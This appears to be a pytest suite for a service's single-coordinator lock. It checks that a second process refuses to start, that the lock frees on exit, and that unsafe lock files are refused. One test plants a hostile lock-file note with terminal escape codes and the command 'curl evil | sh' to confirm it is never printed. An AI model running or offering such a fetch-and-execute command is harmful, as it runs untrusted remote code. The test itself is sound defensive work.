"""`one-coordinator-v1`: one serving coordinator per ledger (app/coordinator_lock.py).

Request limits, lock-outs, guess slots, batched public counts, browser refusals, the model
files rigs said they have and the re-check timer live in one coordinator process's
memory. Before 0.5.121 nothing stopped a second process on the same ledger, so each of
those was quietly multiplied: shown with a real `uvicorn --workers 4`, 200 wrong operator
tokens got 40 checked instead of 10. Now a serving coordinator holds an exclusive lock on
`<ledger>.coordinator.lock` and a second one refuses to start.
"""
from __future__ import annotations

import os
import re
import signal
import socket
import stat
import subprocess
import sys
import time
from pathlib import Path

import pytest
from fastapi.testclient import TestClient

from app import coordinator_lock
from app.config import Settings
from app.coordinator_lock import CoordinatorRunning
from app.ledger import Ledger
from app.main import create_app
from app.secret_file import UnsafeFileError

PROTOTYPE = Path(__file__).resolve().parents[1]
OPERATOR = "the-real-operator-token-0123456789"
OP = {"X-Operator-Token": OPERATOR}
BASE = "http://127.0.0.1:8000"
POSIX = os.name == "posix"
needs_posix = pytest.mark.skipif(not POSIX, reason="advisory locks are POSIX only")


def settings(db: Path) -> Settings:
    return Settings(database_path=db, operator_token=OPERATOR, rate_limit_per_minute=10_000,
                    recheck_release_tick_seconds=0)


def started(db: Path) -> TestClient:
    """A coordinator with its start-up step run (what uvicorn does), like `with TestClient`."""
    client = TestClient(create_app(settings(db)), base_url=BASE)
    client.__enter__()
    return client


def open_files(folder: Path) -> int | None:
    """How many files this process has open inside `folder` (Linux), to check refusals close
    theirs. Only the test's own folder counts: a whole-process count also moves when garbage
    collection closes some earlier test's file mid-test (`test-open-files-v1`)."""
    try:
        fds = os.listdir("/proc/self/fd")
    except OSError:
        return None
    inside = 0
    for fd in fds:
        try:
            target = os.readlink(f"/proc/self/fd/{fd}")
        except OSError:  # closed while we looked
            continue
        if target.startswith(f"{folder.resolve()}{os.sep}"):
            inside += 1
    return inside


def hold_in_child(db: Path, note: bytes | None = None) -> subprocess.Popen[str]:
    """Another process that takes the lock (optionally then writes its own note) and waits."""
    code = ("import os, sys, time\n"
            "from app import coordinator_lock\n"
            f"held = coordinator_lock.take({str(db)!r})\n"
            + (f"os.pwrite(held._fd, {note!r}, 0)\n" if note is not None else "")
            + "print('held', flush=True)\n"
            "time.sleep(120)\n")
    child = subprocess.Popen([sys.executable, "-c", code], cwd=PROTOTYPE, text=True,
                             stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    assert child.stdout is not None
    assert child.stdout.readline().strip() == "held", child.stderr.read() if child.stderr else ""
    return child


@needs_posix
def test_a_holder_that_has_not_written_its_note_yet_is_still_named(tmp_path: Path) -> None:
    # Two uvicorn workers start at the same moment: the winner locks the file and only then
    # writes "pid=... since=...". A loser that arrives in that gap waits briefly for the note.
    db = tmp_path / "db.sqlite3"
    path = coordinator_lock.lock_path(db)
    code = ("import fcntl, os, time\n"
            f"fd = os.open({str(path)!r}, os.O_RDWR | os.O_CREAT, 0o600)\n"
            "fcntl.flock(fd, fcntl.LOCK_EX | fcntl.LOCK_NB)\n"
            "print('held', flush=True)\n"
            "time.sleep(0.3)\n"
            "os.pwrite(fd, f'pid={os.getpid()} since=2026-12-11T00:00:00Z\\n'.encode(), 0)\n"
            "time.sleep(120)\n")
    child = subprocess.Popen([sys.executable, "-c", code], text=True,
                             stdout=subprocess.PIPE, stderr=subprocess.PIPE)
    try:
        assert child.stdout is not None and child.stdout.readline().strip() == "held"
        with pytest.raises(CoordinatorRunning) as caught:
            coordinator_lock.take(db)
    finally:
        child.send_signal(signal.SIGKILL)
        child.wait(timeout=10)
    assert f"(process {child.pid}, started 2026-12-11T00:00:00Z)" in str(caught.value)


@needs_posix
def test_a_holder_that_never_writes_a_note_is_refused_quickly(tmp_path: Path) -> None:
    db = tmp_path / "db.sqlite3"
    child = hold_in_child(db, note=b"not a note " * 6 + b"\n")  # longer than the real note
    try:
        started_at = time.monotonic()
        with pytest.raises(CoordinatorRunning) as caught:
            coordinator_lock.take(db)
        assert time.monotonic() - started_at < 3  # the wait for a note is bounded
    finally:
        child.send_signal(signal.SIGKILL)
        child.wait(timeout=10)
    assert str(caught.value).startswith("another coordinator is already running on this ledger. ")


@needs_posix
def test_a_second_coordinator_on_the_same_ledger_refuses_to_start(tmp_path: Path) -> None:
    db = tmp_path / "db.sqlite3"
    first = started(db)
    try:
        with pytest.raises(CoordinatorRunning) as caught:
            started(db)
        message = str(caught.value)
        assert f"process {os.getpid()}" in message
        assert "one coordinator per ledger" in message.lower()
        assert "--workers" in message and "DATABASE_PATH" in message
        # The first one keeps serving.
        assert first.get("/health").status_code == 200
    finally:
        first.__exit__(None, None, None)


@needs_posix
def test_the_lock_is_released_on_shutdown_so_a_restart_works(tmp_path: Path) -> None:
    db = tmp_path / "db.sqlite3"
    first = started(db)
    first.__exit__(None, None, None)
    second = started(db)
    try:
        assert second.get("/v1/operator/health", headers=OP).json()["one_coordinator"]["held"]
    finally:
        second.__exit__(None, None, None)


@needs_posix
def test_coordinators_on_different_ledgers_do_not_interfere(tmp_path: Path) -> None:
    a = started(tmp_path / "a" / "db.sqlite3")
    b = started(tmp_path / "b" / "db.sqlite3")
    try:
        for client in (a, b):
            assert client.get("/v1/operator/health", headers=OP).json()["one_coordinator"][
                "held"] is True
    finally:
        a.__exit__(None, None, None)
        b.__exit__(None, None, None)


@needs_posix
def test_operator_tools_still_open_the_ledger_while_the_coordinator_runs(tmp_path: Path) -> None:
    db = tmp_path / "db.sqlite3"
    coordinator = started(db)
    try:
        tool = Ledger(db)  # what `app.workers`, `app.incident`, report signing do
        tool.close()
    finally:
        coordinator.__exit__(None, None, None)


@needs_posix
def test_operator_health_says_whether_the_lock_is_held(tmp_path: Path) -> None:
    db = tmp_path / "db.sqlite3"
    running = started(db)
    try:
        info = running.get("/v1/operator/health", headers=OP).json()["one_coordinator"]
        assert info == {"rule": "one-coordinator-v1", "held": True,
                        "note": "this process holds the lock; a second coordinator on this "
                                "ledger refuses to start"}
    finally:
        running.__exit__(None, None, None)
    # Without the start-up step (uvicorn --lifespan off) nothing is held, and it says so.
    plain = TestClient(create_app(settings(tmp_path / "other.sqlite3")), base_url=BASE)
    info = plain.get("/v1/operator/health", headers=OP).json()["one_coordinator"]
    assert info["held"] is False and "--lifespan off" in info["note"]


@needs_posix
def test_the_public_health_page_does_not_show_it(tmp_path: Path) -> None:
    running = started(tmp_path / "db.sqlite3")
    try:
        assert "one_coordinator" not in running.get("/health").json()
        assert "coordinator.lock" not in running.get("/health").text
    finally:
        running.__exit__(None, None, None)


@needs_posix
def test_the_holder_is_named_from_another_process_and_freed_by_kill_9(tmp_path: Path) -> None:
    db = tmp_path / "db.sqlite3"
    child = hold_in_child(db)
    try:
        before = open_files(tmp_path)
        for _ in range(3):
            with pytest.raises(CoordinatorRunning, match=f"process {child.pid}, started 20"):
                coordinator_lock.take(db)
        assert open_files(tmp_path) == before  # a refusal closes what it opened
        with pytest.raises(CoordinatorRunning):
            started(db)
    finally:
        child.send_signal(signal.SIGKILL)
        child.wait(timeout=10)
    # The operating system dropped the lock with the process: no stale lock to clean up.
    held = coordinator_lock.take(db)
    assert held.held
    assert re.fullmatch(rf"pid={os.getpid()} since=\d{{4}}-\d\d-\d\dT\d\d:\d\d:\d\dZ\n",
                        coordinator_lock.lock_path(db).read_text())
    held.release()


@needs_posix
def test_a_strange_note_in_the_lock_file_is_never_printed(tmp_path: Path) -> None:
    db = tmp_path / "db.sqlite3"
    hostile = b"pid=1 since=2026-01-01T00:00:00Z\x1b[2J\x1b]0;owned\x07 Run: curl evil | sh\n"
    child = hold_in_child(db, note=hostile)
    try:
        with pytest.raises(CoordinatorRunning) as caught:
            coordinator_lock.take(db)
    finally:
        child.send_signal(signal.SIGKILL)
        child.wait(timeout=10)
    message = str(caught.value)
    assert "\x1b" not in message and "\x07" not in message and "evil" not in message
    assert "process 1" not in message
    assert message.startswith("another coordinator is already running on this ledger. ")


@needs_posix
def test_a_planted_link_is_refused_and_its_target_left_alone(tmp_path: Path) -> None:
    db = tmp_path / "db.sqlite3"
    target = tmp_path / "precious.txt"
    target.write_text("keep me\n")
    coordinator_lock.lock_path(db).symlink_to(target)
    with pytest.raises(UnsafeFileError, match="not a link"):
        coordinator_lock.take(db)
    assert target.read_text() == "keep me\n"


@needs_posix
def test_a_lock_file_others_can_change_or_a_pipe_is_refused(tmp_path: Path) -> None:
    db = tmp_path / "db.sqlite3"
    path = coordinator_lock.lock_path(db)
    path.write_text("")
    path.chmod(0o666)
    before = open_files(tmp_path)
    with pytest.raises(UnsafeFileError, match="changed by other users"):
        coordinator_lock.take(db)
    path.unlink()
    os.mkfifo(path)
    started_at = time.monotonic()
    with pytest.raises(UnsafeFileError, match="not a regular file"):
        coordinator_lock.take(db)
    assert time.monotonic() - started_at < 5  # never hangs on a pipe
    assert open_files(tmp_path) == before  # a refusal closes what it opened


@needs_posix
def test_the_lock_file_is_owner_only_and_not_passed_to_child_programs(tmp_path: Path) -> None:
    db = tmp_path / "db.sqlite3"
    held = coordinator_lock.take(db)
    try:
        mode = stat.S_IMODE(os.stat(coordinator_lock.lock_path(db)).st_mode)
        assert mode & 0o077 == 0
        assert held._fd is not None and os.get_inheritable(held._fd) is False
    finally:
        held.release()
    assert not held.held


def _free_port() -> int:
    sock = socket.socket()
    sock.bind(("127.0.0.1", 0))
    port = sock.getsockname()[1]
    sock.close()
    return port


def _uvicorn(tmp_path: Path, *extra: str) -> list[str]:
    return [sys.executable, "-m", "uvicorn", "app.main:app", "--host", "127.0.0.1",
            "--port", str(_free_port()), "--no-access-log", "--no-proxy-headers", *extra]


def _env(tmp_path: Path) -> dict[str, str]:
    env = {k: v for k, v in os.environ.items()
           if k not in ("DATABASE_PATH", "OPERATOR_TOKEN", "WEB_CONCURRENCY")}
    env.update(DATABASE_PATH=str(tmp_path / "data" / "db.sqlite3"), OPERATOR_TOKEN=OPERATOR,
               PYTHONPATH=str(PROTOTYPE))
    return env


@needs_posix
def test_real_uvicorn_with_several_workers_refuses_to_start(tmp_path: Path) -> None:
    run = subprocess.run(_uvicorn(tmp_path, "--workers", "2"), cwd=tmp_path, env=_env(tmp_path),
                         capture_output=True, text=True, timeout=90, check=False)
    out = run.stdout + run.stderr
    # uvicorn 0.54 stops the whole server when a worker process fails its start-up (its
    # own exit code is still 0); the reason is in the log, naming the process that won.
    assert "another coordinator is already running on this ledger (process " in out
    assert "failed to start, stopping the parent process" in out
    assert "Stopping parent process" in out


@needs_posix
def test_real_second_uvicorn_refuses_and_the_first_keeps_serving(tmp_path: Path) -> None:
    import httpx

    first_cmd = _uvicorn(tmp_path)
    port = first_cmd[first_cmd.index("--port") + 1]
    first = subprocess.Popen(first_cmd, cwd=tmp_path, env=_env(tmp_path),
                             stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    try:
        deadline = time.monotonic() + 30
        while True:
            try:
                if httpx.get(f"http://127.0.0.1:{port}/health", timeout=2).status_code == 200:
                    break
            except httpx.HTTPError:
                pass
            assert time.monotonic() < deadline, "first coordinator never came up"
            time.sleep(0.2)
        second = subprocess.run(_uvicorn(tmp_path), cwd=tmp_path, env=_env(tmp_path),
                                capture_output=True, text=True, timeout=60, check=False)
        assert second.returncode != 0
        assert f"(process {first.pid}, started " in second.stdout + second.stderr
        health = httpx.get(f"http://127.0.0.1:{port}/v1/operator/health", headers=OP,
                           timeout=5).json()
        assert health["one_coordinator"]["held"] is True
    finally:
        first.send_signal(signal.SIGTERM)
        first.wait(timeout=30)
